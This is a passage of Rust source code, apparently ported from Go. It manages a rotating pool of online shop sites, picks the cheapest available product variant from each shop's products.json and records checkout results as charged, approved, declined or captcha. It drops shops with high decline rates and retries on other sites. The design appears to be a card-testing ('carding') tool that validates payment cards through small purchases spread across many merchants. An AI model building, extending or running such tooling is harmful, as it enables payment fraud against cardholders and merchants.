        // 9,99 -> 9.99 (decimal comma) but 1,299 -> 1299 (thousands)
        let last_len = num.rsplit(',').next().map(str::len).unwrap_or(0);
        if last_len == 2 {
            num = num.replace(',', ".");
        } else {
            num = num.replace(',', "");
        }
    }
    num.parse::<f64>().ok()
}

/// Parses a price string such as `$19.99 USD`, `9,99 USD`, `1,299.00 USD` or
/// `EUR 9.99` (Go `parsePriceFloat`). Returns [`SITE_PRICE_UNKNOWN`] when no
/// token can be parsed.
pub fn parse_price_float(raw: &str) -> f64 {
    for tok in raw.split_whitespace() {
        if let Some(value) = site_parse_price_token(tok) {
            return value;
        }
    }
    SITE_PRICE_UNKNOWN
}

// ---------------------------------------------------------------------------
// Pool file loaders (Go loadSiteInfoJSON / loadSiteInfoTxt parity)
// ---------------------------------------------------------------------------

fn site_json_raw_to_string(raw: Option<&Value>) -> String {
    match raw {
        None | Some(Value::Null) => String::new(),
        Some(Value::String(text)) => text.clone(),
        Some(other) => other.to_string(),
    }
}

/// Parses a `sites.json` file (JSON list of objects with `Site`, `VariantId`
/// and `Lowest_Variant_Price`) into a map keyed by normalized URL. Missing or
/// malformed files return `None` (Go `loadSiteInfoJSON`).
pub fn load_site_info_json<P: AsRef<Path>>(path: P) -> Option<HashMap<String, SiteInfo>> {
    let data = fs::read_to_string(path).ok()?;
    let entries: Vec<Value> = serde_json::from_str(&data).ok()?;
    let mut out = HashMap::with_capacity(entries.len());
    for raw in entries {
        let Value::Object(obj) = raw else {
            continue;
        };
        let site = site_normalize_url(&site_json_raw_to_string(obj.get("Site")));
        if site.is_empty() {
            continue;
        }
        let variant_id = site_json_raw_to_string(obj.get("VariantId"))
            .trim()
            .to_string();
        if variant_id.is_empty() {
            continue; // a site without a variant id is unusable
        }
        let price = parse_price_float(&site_json_raw_to_string(obj.get("Lowest_Variant_Price")));
        out.insert(
            site.clone(),
            SiteInfo {
                url: site,
                variant_id,
                price,
                price_known: true,
            },
        );
    }
    Some(out)
}

/// Parses a plain URL list (`sites.txt`): blank lines and `#` comments are
/// skipped, URLs are normalized, price is unknown. Missing files return `None`
/// (Go `loadSiteInfoTxt`).
pub fn load_site_info_txt<P: AsRef<Path>>(path: P) -> Option<HashMap<String, SiteInfo>> {
    let data = fs::read_to_string(path).ok()?;
    let mut out = HashMap::new();
    for line in data.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let site = site_normalize_url(trimmed);
        if site.is_empty() {
            continue;
        }
        out.insert(
            site.clone(),
            SiteInfo {
                url: site,
                variant_id: String::new(),
                price: SITE_PRICE_UNKNOWN,
                price_known: false,
            },
        );
    }
    Some(out)
}

// ---------------------------------------------------------------------------
// Persistent deny-list (Go pool.go parity)
// ---------------------------------------------------------------------------

pub fn env_or_default(name: &str, default: &str) -> String {
    match std::env::var(name) {
        Ok(value) if !value.trim().is_empty() => value.trim().to_string(),
        _ => default.to_string(),
    }
}

fn sites_deny_list_path() -> PathBuf {
    PathBuf::from(env_or_default("SITES_DENYLIST", "sites.evicted.txt"))
}

/// Reads a deny-list file into normalized, deduped entries (blank lines and
/// `#` comments skipped). Missing files yield an empty list.
pub fn read_deny_list_file<P: AsRef<Path>>(path: P) -> Vec<String> {
    let data = match fs::read_to_string(path) {
        Ok(data) => data,
        Err(_) => return Vec::new(),
    };
    let mut set = HashSet::new();
    for line in data.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let norm = site_normalize_url(trimmed);
        if !norm.is_empty() {
            set.insert(norm);
        }
    }
    set.into_iter().collect()
}

/// Reports whether `site_url` is covered by any deny-list entry. Host matching
/// is case-insensitive (Go `denyListMatches`).
pub fn deny_list_matches(site_url: &str, denied: &[String]) -> bool {
    let norm = site_normalize_url(site_url);
    if norm.is_empty() {
        return false;
    }
    let norm_lower = norm.to_lowercase();
    for entry in denied {
        if site_url_matches(site_url, entry) {
            return true;
        }
        if norm_lower == site_normalize_url(entry).to_lowercase() {
            return true;
        }
    }
    false
}

struct GlobalDenyList {
    loaded: bool,
    set: HashSet<String>,
}

static GLOBAL_DENY_LIST: OnceLock<Mutex<GlobalDenyList>> = OnceLock::new();

fn global_deny_list() -> &'static Mutex<GlobalDenyList> {
    GLOBAL_DENY_LIST.get_or_init(|| {
        Mutex::new(GlobalDenyList {
            loaded: false,
            set: HashSet::new(),
        })
    })
}

fn deny_list_load_locked(state: &mut GlobalDenyList) {
    if state.loaded {
        return;
    }
    state.loaded = true;
    for entry in read_deny_list_file(sites_deny_list_path()) {
        state.set.insert(entry);
    }
}

/// Returns the normalized entries of the global persistent deny-list.
pub fn denied_sites() -> Vec<String> {
    let mutex = global_deny_list();
    let mut state = mutex.lock().unwrap_or_else(|err| err.into_inner());
    deny_list_load_locked(&mut state);
    state.set.iter().cloned().collect()
}

fn open_deny_append(path: &Path) -> std::io::Result<fs::File> {
    let mut options = OpenOptions::new();
    options.create(true).append(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o644);
    }
    options.open(path)
}

fn append_deny_line(path: &Path, norm: &str) -> bool {
    let mut file = match open_deny_append(path) {
        Ok(file) => file,
        Err(_) => return false,
    };
    file.write_all(format!("{norm}\n").as_bytes()).is_ok()
}

/// Appends the normalized site URL to a specific deny-list file if not already
/// present (dedupe by normalized exact entry, matching Go). Returns true when
/// appended.
pub fn deny_list_site_to_path<P: AsRef<Path>>(site_url: &str, deny_list_path: P) -> bool {
    let norm = site_normalize_url(site_url);
    if norm.is_empty() {
        return false;
    }
    let path = deny_list_path.as_ref();
    let existing = read_deny_list_file(path);
    if existing.iter().any(|entry| entry == &norm) {
        return false;
    }
    append_deny_line(path, &norm)
}

/// Records a site in the global persistent deny-list (path from
/// `SITES_DENYLIST`, default `sites.evicted.txt`) so it is never selected
/// again, even after restart. Append-only. Returns true when newly appended.
pub fn deny_list_site(site_url: &str) -> bool {
    let norm = site_normalize_url(site_url);
    if norm.is_empty() {
        return false;
    }
    let mutex = global_deny_list();
    let mut state = mutex.lock().unwrap_or_else(|err| err.into_inner());
    deny_list_load_locked(&mut state);
    if !state.set.insert(norm.clone()) {
        return false; // already denied
    }
    append_deny_line(&sites_deny_list_path(), &norm)
}

// ---------------------------------------------------------------------------
// Pool loading and global pool storage (Go pool.go / sites.go parity)
// ---------------------------------------------------------------------------

static GLOBAL_SITE_POOL: OnceLock<Mutex<HashMap<String, SiteInfo>>> = OnceLock::new();

fn global_site_pool() -> &'static Mutex<HashMap<String, SiteInfo>> {
    GLOBAL_SITE_POOL.get_or_init(|| Mutex::new(HashMap::new()))
}

/// Returns a copy of the current global in-memory pool.
pub fn site_infos() -> HashMap<String, SiteInfo> {
    let mutex = global_site_pool();
    mutex.lock().unwrap_or_else(|err| err.into_inner()).clone()
}

/// Replaces the global in-memory pool with a copy of `pool` (Go
/// `storeSitePool`).
pub fn store_site_pool(pool: &HashMap<String, SiteInfo>) {
    let mutex = global_site_pool();
    let mut guard = mutex.lock().unwrap_or_else(|err| err.into_inner());
    *guard = pool.clone();
}

/// Reports whether the site is part of the current global pool (Go
/// `poolHasSite`).
pub fn pool_has_site(site_url: &str) -> bool {
    if site_url.trim().is_empty() {
        return false;
    }
    let pool = site_infos();
    pool.keys().any(|url| site_url_matches(url, site_url))
}

/// Startup loader with explicit paths: prefers `sites_json_path`, falls back
/// to `sites_txt_path`, then filters entries matching the deny-list file (Go
/// `loadSitePool`).
pub fn load_site_pool_from_paths<P: AsRef<Path>, Q: AsRef<Path>, R: AsRef<Path>>(
    sites_json_path: P,
    sites_txt_path: Q,
    deny_list_path: R,
) -> HashMap<String, SiteInfo> {
    let mut pool = match load_site_info_json(sites_json_path) {
        Some(pool) => pool,
        None => load_site_info_txt(sites_txt_path).unwrap_or_default(),
    };
    let denied = read_deny_list_file(deny_list_path);
    if denied.is_empty() {
        return pool;
    }
    pool.retain(|url, _| !deny_list_matches(url, &denied));
    pool
}

/// Go-default startup loader (`SITES_JSON`/`sites.json` preferred,
/// `SITES_FILE`/`sites.txt` fallback, `SITES_DENYLIST`/`sites.evicted.txt`).
pub fn load_site_pool() -> HashMap<String, SiteInfo> {
    let json_path = env_or_default("SITES_JSON", "sites.json");
    let txt_path = env_or_default("SITES_FILE", "sites.txt");
    let deny_path = env_or_default("SITES_DENYLIST", "sites.evicted.txt");
    load_site_pool_from_paths(json_path, txt_path, deny_path)
}

/// Convenience port loader: uses `rust-sh/sites.json` when present, otherwise
/// `rust-sh/sites.txt`, then applies the persistent deny-list. Falls back to
/// `sites.txt` in the cwd when invoked from inside `rust-sh/`.
pub fn load_rust_site_pool() -> HashMap<String, SiteInfo> {
    let json_path = env_or_default("SITES_JSON", "rust-sh/sites.json");
    let mut txt_path = env_or_default("SITES_FILE", "rust-sh/sites.txt");
    if txt_path == "rust-sh/sites.txt"
        && !Path::new(&txt_path).exists()
        && Path::new("sites.txt").exists()
    {
        txt_path = "sites.txt".to_string();
    }
    let deny_path = env_or_default("SITES_DENYLIST", "sites.evicted.txt");
    load_site_pool_from_paths(json_path, txt_path, deny_path)
}

// ---------------------------------------------------------------------------
// Health statistics (Go recordSiteResult / siteHealthy parity)
// ---------------------------------------------------------------------------

static GLOBAL_SITE_STATS: OnceLock<Mutex<HashMap<String, SiteStat>>> = OnceLock::new();

fn global_site_stats() -> &'static Mutex<HashMap<String, SiteStat>> {
    GLOBAL_SITE_STATS.get_or_init(|| Mutex::new(HashMap::new()))
}

fn current_unix_seconds() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_secs() as i64)
        .unwrap_or(0)
}

/// Records one checkout outcome (`charged`, `approved`, `declined`; anything
/// else counts as `error`, matching Go). Returns false for an empty site URL.
pub fn record_site_result(site_url: &str, outcome: &str) -> bool {
    record_site_result_at(site_url, outcome, current_unix_seconds())
}

/// Clock-injected variant of [`record_site_result`] for deterministic tests.
pub fn record_site_result_at(site_url: &str, outcome: &str, now: i64) -> bool {
    if site_url.is_empty() {
        return false;
    }
    let mutex = global_site_stats();
    let mut stats = mutex.lock().unwrap_or_else(|err| err.into_inner());
    let stat = stats.entry(site_url.to_string()).or_default();
    match outcome {
        "charged" => stat.charged += 1,
        "approved" => stat.approved += 1,
        "declined" => stat.declined += 1,
        _ => stat.errors += 1,
    }
    stat.last_ts = now;
    true
}

/// Reports whether a site may still be used (Go `siteHealthy`). Missing stats
/// are healthy. Stats older than the TTL (strictly `> 86400s`) are dropped so
/// the site gets a fresh chance. Fewer than 8 samples are healthy; otherwise
/// `(declined + errors) / samples <= 0.78`.
pub fn site_healthy(site_url: &str, now: i64) -> bool {
    if site_url.is_empty() {
        return true;
    }
    let mutex = global_site_stats();
    let mut stats = mutex.lock().unwrap_or_else(|err| err.into_inner());
    let (last_ts, samples, bad) = match stats.get(site_url) {
        None => return true,
        Some(stat) => (
            stat.last_ts,
            stat.charged + stat.approved + stat.declined + stat.errors,
            stat.declined + stat.errors,
        ),
    };
    if now.saturating_sub(last_ts) > SITE_STATS_TTL_SECONDS {
        stats.remove(site_url);
        return true;
    }
    if samples < SITE_STATS_MIN_SAMPLES {
        return true;
    }
    let ratio = bad as f64 / samples as f64;
    ratio <= SITE_STATS_DECLINE_CAP
}

/// Returns a copy of the tracked per-site statistics.
pub fn site_stats_snapshot() -> HashMap<String, SiteStat> {
    let mutex = global_site_stats();
    mutex.lock().unwrap_or_else(|err| err.into_inner()).clone()
}

/// Returns the number of tracked sites.
pub fn site_stats_total() -> usize {
    let mutex = global_site_stats();
    mutex.lock().unwrap_or_else(|err| err.into_inner()).len()
}

// ---------------------------------------------------------------------------
// Eviction (Go evictSite / evictRewriteJSONFile / evictRewriteTxtFile parity)
// ---------------------------------------------------------------------------

/// Drops a site from the global in-memory pool and, when `source_path` points
/// at a `.json` or `.txt` site file, atomically rewrites that file without the
/// site. Returns true when the site was present in the in-memory pool.
pub fn evict_site(site_url: &str, source_path: Option<&Path>) -> bool {
    if site_url.trim().is_empty() {
        return false;
    }
    let mut removed = false;
    {
        let mutex = global_site_pool();
        let mut pool = mutex.lock().unwrap_or_else(|err| err.into_inner());
        let matches: Vec<String> = pool
            .keys()
            .filter(|url| site_url_matches(url, site_url))
            .cloned()
            .collect();
        if !matches.is_empty() {
            removed = true;
            for key in matches {
                pool.remove(&key);
            }
        }
    }
    if let Some(path) = source_path {
        if !path.as_os_str().is_empty() {
            let lower = path.to_string_lossy().to_ascii_lowercase();
            if lower.ends_with(".json") {
                evict_rewrite_json_file(path, site_url);
            } else if lower.ends_with(".txt") {
                evict_rewrite_txt_file(path, site_url);
            }
        }
    }
    removed
}

fn evict_json_entry_matches(raw: &Value, site_url: &str) -> bool {
    let Value::Object(obj) = raw else {
        return false;
    };
    let Some(site) = obj.get("Site") else {
        return false;
    };
    site_url_matches(&site_json_raw_to_string(Some(site)), site_url)
}

/// Rewrites a `sites.json` file without the evicted site (atomic temp+rename).
pub fn evict_rewrite_json_file<P: AsRef<Path>>(path: P, site_url: &str) {
    let path = path.as_ref();
    let data = match fs::read_to_string(path) {
        Ok(data) => data,
        Err(_) => return, // missing file is not an error
    };
    let entries: Vec<Value> = match serde_json::from_str(&data) {
        Ok(entries) => entries,
        Err(_) => return, // malformed file, leave it alone
    };
    let mut kept = Vec::with_capacity(entries.len());
    let mut changed = false;
    for raw in entries {
        if evict_json_entry_matches(&raw, site_url) {
            changed = true;
            continue;
        }
        kept.push(raw);
    }
    if !changed {
        return;
    }
    let mut output = match serde_json::to_string_pretty(&kept) {
        Ok(text) => text,
        Err(_) => return,
    };
    output.push('\n');
    let _ = site_atomic_write_file(path, output.as_bytes());
}

/// Rewrites a plain URL list without the evicted site (atomic temp+rename).
pub fn evict_rewrite_txt_file<P: AsRef<Path>>(path: P, site_url: &str) {
    let path = path.as_ref();
    let data = match fs::read_to_string(path) {
        Ok(data) => data,
        Err(_) => return, // missing file is not an error
    };
    let lines: Vec<&str> = data.split('\n').collect();
    let mut kept = Vec::with_capacity(lines.len());
    let mut changed = false;
    for line in lines {
        let trimmed = line.trim();
        if !trimmed.is_empty() && !trimmed.starts_with('#') && site_url_matches(trimmed, site_url) {
            changed = true;
            continue;
        }
        kept.push(line);
    }
    if !changed {
        return;
    }
    let _ = site_atomic_write_file(path, kept.join("\n").as_bytes());
}

static SITE_ATOMIC_TMP_COUNTER: AtomicU64 = AtomicU64::new(0);

/// Writes `data` to `path` through a unique temp file in the same directory
/// followed by a rename, so readers never observe a partial file. Preserves
/// the target file's permissions when it already exists.
pub fn site_atomic_write_file<P: AsRef<Path>>(path: P, data: &[u8]) -> std::io::Result<()> {
    let path = path.as_ref();
    let parent = path
        .parent()
        .filter(|parent| !parent.as_os_str().is_empty())
        .unwrap_or_else(|| Path::new("."));
    let base = path
        .file_name()
        .map(|name| name.to_string_lossy().into_owned())
        .unwrap_or_else(|| "site-file".to_string());
    let mut tmp_path = PathBuf::new();
    let mut file = None;
    for _ in 0..64 {
        let counter = SITE_ATOMIC_TMP_COUNTER.fetch_add(1, Ordering::Relaxed);
        let candidate = parent.join(format!("{base}.tmp-{}-{}", std::process::id(), counter));
        match OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&candidate)
        {
            Ok(handle) => {
                tmp_path = candidate;
                file = Some(handle);
                break;
            }
            Err(err) if err.kind() == std::io::ErrorKind::AlreadyExists => continue,
            Err(err) => return Err(err),
        }
    }
    let mut file = match file {
        Some(file) => file,
        None => {
            return Err(std::io::Error::new(
                std::io::ErrorKind::AlreadyExists,
                "could not create unique temp file",
            ))
        }
    };
    if let Err(err) = file.write_all(data) {
        drop(file);
        let _ = fs::remove_file(&tmp_path);
        return Err(err);
    }
    if let Err(err) = file.flush() {
        drop(file);
        let _ = fs::remove_file(&tmp_path);
        return Err(err);
    }
    drop(file);
    if let Ok(metadata) = fs::metadata(path) {
        let _ = fs::set_permissions(&tmp_path, metadata.permissions());
    }
    if let Err(err) = fs::rename(&tmp_path, path) {
        let _ = fs::remove_file(&tmp_path);
        return Err(err);
    }
    Ok(())
}

/// Evicts a site from the global pool and appends it to the global deny-list.
/// Returns true when it was present in the global pool.
pub fn evict_and_deny_site(site_url: &str, source_path: Option<&Path>) -> bool {
    let removed = evict_site(site_url, source_path);
    deny_list_site(site_url);
    removed
}

/// Path-parameterized eviction + deny-list persistence helper.
pub fn evict_and_deny_site_to_path<P: AsRef<Path>>(
    site_url: &str,
    source_path: Option<&Path>,
    deny_list_path: P,
) -> bool {
    let removed = evict_site(site_url, source_path);
    deny_list_site_to_path(site_url, deny_list_path);
    removed
}

const SITE_CODE_EVICT_EXACT: &[&str] = &[
    "VALIDATION_CUSTOM",
    "UNSUPPORTED_GATEWAY",
    "VARIANT_UNAVAILABLE",
    "MERCHANDISE_OUT_OF_STOCK",
];
const SITE_CODE_EVICT_SUBSTRINGS: &[&str] = &["merchan", "product"];

/// Reports whether Go's `isCodeEvictable` would drop the site for this code.
pub fn is_site_code_evictable(code: &str) -> bool {
    if code.is_empty() {
        return false;
    }
    let normalized = code.trim().to_ascii_uppercase();
    if SITE_CODE_EVICT_EXACT
        .iter()
        .any(|exact| *exact == normalized)
    {
        return true;
    }
    let lower = normalized.to_ascii_lowercase();
    SITE_CODE_EVICT_SUBSTRINGS
        .iter()
        .any(|needle| lower.contains(needle))
}

/// Enforces the Go handleCheck eviction rule: when an auto-picked site emits an
/// evictable code, evict + deny it (pinned sites are caller-owned and never
/// evicted). Returns true when the site was evicted.
pub fn evict_site_on_evictable_code_to_path<P: AsRef<Path>>(
    site_url: &str,
    code: &str,
    pinned: bool,
    source_path: Option<&Path>,
    deny_list_path: P,
) -> bool {
    if pinned || code.is_empty() || !is_site_code_evictable(code) {
        return false;
    }
    evict_and_deny_site_to_path(site_url, source_path, deny_list_path);
    true
}

/// Global-deny-list variant of [`evict_site_on_evictable_code_to_path`].
pub fn evict_site_on_evictable_code(
    site_url: &str,
    code: &str,
    pinned: bool,
    source_path: Option<&Path>,
) -> bool {
    if pinned || code.is_empty() || !is_site_code_evictable(code) {
        return false;
    }
    evict_and_deny_site(site_url, source_path);
    true
}

// ---------------------------------------------------------------------------
// Weighted selection (Go pickSiteFromPool parity)
// ---------------------------------------------------------------------------

/// Price tier of a site; unknown prices are treated as the mid tier.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SitePriceTier {
    Budget,
    Mid,
    High,
}

pub fn site_price_tier(info: &SiteInfo) -> SitePriceTier {
    if !info.price_known {
        return SitePriceTier::Mid;
    }
    if info.price <= SITE_TIER_BUDGET_MAX {
        SitePriceTier::Budget
    } else if info.price <= SITE_TIER_MID_MAX {
        SitePriceTier::Mid
    } else {
        SitePriceTier::High
    }
}

/// Dependency-free splitmix64 PRNG seeded from time + atomic counter.
#[derive(Debug, Clone)]
pub struct SiteRng {
    state: u64,
}

static SITE_RNG_COUNTER: AtomicU64 = AtomicU64::new(0x6A09_E667_F3BC_C909);

impl SiteRng {
    pub fn new(seed: u64) -> Self {
        let state = if seed == 0 {
            0x9E37_79B9_7F4A_7C15
        } else {
            seed
        };
        Self { state }
    }

    pub fn from_entropy() -> Self {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|duration| duration.as_nanos() as u64)
            .unwrap_or(0);
        let counter = SITE_RNG_COUNTER.fetch_add(0x9E37_79B9_7F4A_7C15, Ordering::Relaxed);
        Self::new(
            nanos
                ^ counter.rotate_left(17)
                ^ ((std::process::id() as u64) << 32)
                ^ 0xA076_1D64_78BD_642F,
        )
    }

    pub fn next_u64(&mut self) -> u64 {
        self.state = self.state.wrapping_add(0x9E37_79B9_7F4A_7C15);
        let mut z = self.state;
        z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
        z ^ (z >> 31)
    }

    /// Uniform float in `[0, 1)`.
    pub fn next_f64(&mut self) -> f64 {
        ((self.next_u64() >> 11) as f64) * (1.0 / ((1u64 << 53) as f64))
    }

    /// Uniform index in `0..bound` (`0` for `bound <= 1`).
    pub fn gen_index(&mut self, bound: usize) -> usize {
        if bound <= 1 {
            0
        } else {
            (self.next_u64() % bound as u64) as usize
        }
    }
}

fn site_pick_from_tier<F: FnMut(usize) -> usize>(
    tier: &[String],
    pick_index: &mut F,
) -> Option<String> {
    if tier.is_empty() {
        return None;
    }
    let index = pick_index(tier.len()) % tier.len();
    Some(tier[index].clone())
}

/// Deterministic selection with injected tier roll and intra-tier index picker.
///
/// Filter order matches Go `pickSiteFromPool`:
/// 1. max price ceiling (when set, unknown-priced sites are excluded)
/// 2. drop known price `<= 0.01`
/// 3. drop tried URLs
/// 4. drop unhealthy sites
/// 5. weighted tier pick (budget 60%, mid 30%, high 10%), fallback to the
///    first non-empty tier.
pub fn pick_site_from_pool_with_roll<F>(
    pool: &HashMap<String, SiteInfo>,
    tried: Option<&HashSet<String>>,
    max_price: Option<f64>,
    roll: f64,
    mut pick_index: F,
) -> Option<String>
where
    F: FnMut(usize) -> usize,
{
    if pool.is_empty() {
        return None;
    }
    let now = current_unix_seconds();
    let mut budget: Vec<String> = Vec::new();
    let mut mid: Vec<String> = Vec::new();
    let mut high: Vec<String> = Vec::new();
    for (url, info) in pool {
        if let Some(max) = max_price {
            if !info.price_known || info.price > max {
                continue;
            }
        }
        if info.price_known && info.price <= SITE_MIN_USABLE_PRICE {
            continue;
        }
        if let Some(tried_urls) = tried {
            if tried_urls.contains(url) {
                continue;
            }
        }
        if !site_healthy(url, now) {
            continue;
        }
        match site_price_tier(info) {
            SitePriceTier::Budget => budget.push(url.clone()),
            SitePriceTier::Mid => mid.push(url.clone()),
            SitePriceTier::High => high.push(url.clone()),
        }
    }
    let total = budget.len() + mid.len() + high.len();
    if total == 0 {
        return None;
    }
    if total == 1 {
        return budget
            .first()
            .or_else(|| mid.first())
            .or_else(|| high.first())
            .cloned();
    }
    if roll < SITE_TIER_BUDGET_CUT && !budget.is_empty() {
        return site_pick_from_tier(&budget, &mut pick_index);
    }
    if roll < SITE_TIER_MID_CUT && !mid.is_empty() {
        return site_pick_from_tier(&mid, &mut pick_index);
    }
    if !high.is_empty() {
        return site_pick_from_tier(&high, &mut pick_index);
    }
    // fallback: first non-empty tier
    if !budget.is_empty() {
        site_pick_from_tier(&budget, &mut pick_index)
    } else if !mid.is_empty() {
        site_pick_from_tier(&mid, &mut pick_index)
    } else {
        site_pick_from_tier(&high, &mut pick_index)
    }
}

/// Random weighted selection from `pool` using the dependency-free [`SiteRng`].
pub fn pick_site_from_pool(
    pool: &HashMap<String, SiteInfo>,
    tried: Option<&HashSet<String>>,
    max_price: Option<f64>,
) -> Option<String> {
    let mut rng = SiteRng::from_entropy();
    let roll = rng.next_f64();
    pick_site_from_pool_with_roll(pool, tried, max_price, roll, |bound| rng.gen_index(bound))
}

/// Go handleCheck attempt-site helper: a non-empty pinned site bypasses random
/// selection (and pool membership / price ceiling) and is returned normalized.
/// Otherwise the next fresh site is selected with `tried` as the per-request
/// exclusion set. The chosen site is inserted into `tried` so a retry (max 3
/// total attempts, [`SITE_MAX_ATTEMPTS`]) picks a different site.
pub fn select_attempt_site(
    pool: &HashMap<String, SiteInfo>,
    pinned: Option<&str>,
    tried: &mut HashSet<String>,
    max_price: Option<f64>,
) -> Option<String> {
    if let Some(raw) = pinned {
        let normalized = site_normalize_url(raw);
        if !normalized.is_empty() {
            tried.insert(normalized.clone());
            return Some(normalized);
        }
    }
    let site = pick_site_from_pool(pool, Some(tried), max_price)?;
    tried.insert(site.clone());
    Some(site)
}

// ---------------------------------------------------------------------------
// Generic product selection (/products.json)
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq)]
pub struct ProductSelection {
    pub product_id: String,
    pub variant_id: String,
    pub handle: String,
    pub requires_shipping: bool,
    pub price: f64,
    pub currency: Option<String>,
}

impl ProductSelection {
    pub fn from_products_json(text: &str) -> Result<Self> {
        let value: Value = serde_json::from_str(text)?;
        Self::from_value(&value)
    }

    pub fn from_value(value: &Value) -> Result<Self> {
        let products = value
            .get("products")
            .and_then(Value::as_array)
            .ok_or_else(|| invalid_input_error("products JSON must contain a products array"))?;
        let root_currency = value
            .get("currency")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|currency| !currency.is_empty())
            .map(str::to_string);
        for product in products {
            if is_gift_card_product(product) {
                continue;
            }
            if product.get("available").and_then(Value::as_bool) == Some(false) {
                continue;
            }
            let product_id = match json_scalar_id(product.get("id")) {
                Some(id) => id,
                None => continue,
            };
            let handle = product
                .get("handle")
                .and_then(Value::as_str)
                .unwrap_or("")
                .trim()
                .to_string();
            let product_currency = first_currency_string(product).or_else(|| root_currency.clone());
            let variants = match product.get("variants").and_then(Value::as_array) {
                Some(variants) => variants,
                None => continue,
            };
            for variant in variants {
                if is_gift_card_variant(variant) {
                    continue;
                }
                if variant.get("available").and_then(Value::as_bool) == Some(false) {
                    continue;
                }
                if variant.get("sold_out").and_then(Value::as_bool) == Some(true) {
                    continue;
                }
                let variant_id = match json_scalar_id(variant.get("id")) {
                    Some(id) => id,
                    None => continue,
                };
                let price = match parse_product_price(variant.get("price")) {
                    Some(price) if price.is_finite() && price > 0.0 => price,
                    _ => continue,
                };
                let requires_shipping = variant
                    .get("requires_shipping")
                    .and_then(Value::as_bool)
                    .unwrap_or(true);
                let currency = first_currency_string(variant).or_else(|| product_currency.clone());
                return Ok(Self {
                    product_id,
                    variant_id,
                    handle,
                    requires_shipping,
                    price,
                    currency,
                });
            }
        }
        Err(invalid_input_error(
            "no available non-giftcard variant with id and price > 0",
        ))
    }
}

pub fn select_product_from_products_json(text: &str) -> Result<ProductSelection> {
    ProductSelection::from_products_json(text)
}

pub fn select_product_from_json(text: &str) -> Result<ProductSelection> {
    ProductSelection::from_products_json(text)
}

pub fn select_product(value: &Value) -> Result<ProductSelection> {
    ProductSelection::from_value(value)
}

fn json_scalar_id(value: Option<&Value>) -> Option<String> {
    match value? {
        Value::String(text) => {
            let trimmed = text.trim();
            if trimmed.is_empty() {
                None
            } else {
                Some(trimmed.to_string())
            }
        }
        Value::Number(number) => Some(number.to_string()),
        _ => None,
    }
}

fn first_currency_string(value: &Value) -> Option<String> {
    for key in ["currency", "currencyCode", "currency_code"] {
        if let Some(text) = value.get(key).and_then(Value::as_str) {
            let trimmed = text.trim();
            if !trimmed.is_empty() {
                return Some(trimmed.to_string());
            }
        }
    }
    None
}

fn parse_product_price(value: Option<&Value>) -> Option<f64> {
    let value = value?;
    if let Some(number) = value.as_f64() {
        return Some(number);
    }
    let text = value.as_str()?.trim();
    if text.is_empty() {
        return None;
    }
    if let Ok(parsed) = text.parse::<f64>() {
        return Some(parsed);
    }
    let cleaned: String = text
        .chars()
        .filter(|ch| ch.is_ascii_digit() || *ch == '.' || *ch == '-')
        .collect();
    if cleaned.is_empty() || cleaned == "-" || cleaned == "." {
        None
    } else {
        cleaned.parse::<f64>().ok()
    }
}

fn text_indicates_gift_card(value: &str) -> bool {
    let lower = value.trim().to_ascii_lowercase();
    lower.contains("gift card")
        || lower.contains("gift_card")
        || lower.contains("gift-card")
        || lower.contains("giftcard")
}

fn is_gift_card_product(product: &Value) -> bool {
    for key in ["gift_card", "giftCard", "is_gift_card", "isGiftCard"] {
        if product.get(key).and_then(Value::as_bool) == Some(true) {
            return true;
        }
    }
    for key in ["product_type", "productType", "type"] {
        if product
            .get(key)
            .and_then(Value::as_str)
            .map(text_indicates_gift_card)
            .unwrap_or(false)
        {
            return true;
        }
    }
    if product
        .get("handle")
        .and_then(Value::as_str)
        .map(text_indicates_gift_card)
        .unwrap_or(false)
    {
        return true;
    }
    if let Some(tags) = product.get("tags") {
        if let Some(tags) = tags.as_array() {
            if tags
                .iter()
                .filter_map(Value::as_str)
                .any(text_indicates_gift_card)
            {
                return true;
            }
        } else if let Some(tags) = tags.as_str() {
            if tags.split(',').any(text_indicates_gift_card) {
                return true;
            }
        }
    }
    false
}

fn is_gift_card_variant(variant: &Value) -> bool {
    for key in ["gift_card", "giftCard", "is_gift_card", "isGiftCard"] {
        if variant.get(key).and_then(Value::as_bool) == Some(true) {
            return true;
        }
    }
    variant
        .get("title")
        .and_then(Value::as_str)
        .map(text_indicates_gift_card)
        .unwrap_or(false)
}

// ---------------------------------------------------------------------------
// Experiment run recording (JSONL)
// ---------------------------------------------------------------------------

/// Observed/interpreted checkout outcome categories.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum RunOutcome {
    CaptchaRequired,
    ApprovedOnly,
    Charged,
    Declined,
    Error,
    Timeout,
    Unknown,
}

impl RunOutcome {
    pub fn as_str(self) -> &'static str {
        match self {
            RunOutcome::CaptchaRequired => "CAPTCHA_REQUIRED",
            RunOutcome::ApprovedOnly => "APPROVED_ONLY",
            RunOutcome::Charged => "CHARGED",
            RunOutcome::Declined => "DECLINED",
            RunOutcome::Error => "ERROR",
            RunOutcome::Timeout => "TIMEOUT",
            RunOutcome::Unknown => "UNKNOWN",
        }
    }

    pub fn parse(value: &str) -> Option<Self> {
        match value.trim().to_ascii_uppercase().as_str() {
            "CAPTCHA_REQUIRED" => Some(RunOutcome::CaptchaRequired),
            "APPROVED_ONLY" => Some(RunOutcome::ApprovedOnly),
            "CHARGED" => Some(RunOutcome::Charged),
            "DECLINED" => Some(RunOutcome::Declined),
            "ERROR" => Some(RunOutcome::Error),
            "TIMEOUT" => Some(RunOutcome::Timeout),
            "UNKNOWN" => Some(RunOutcome::Unknown),
            _ => None,
        }
    }

    /// Outcome success indicator: 1.0 only for `CHARGED` / `APPROVED_ONLY`,
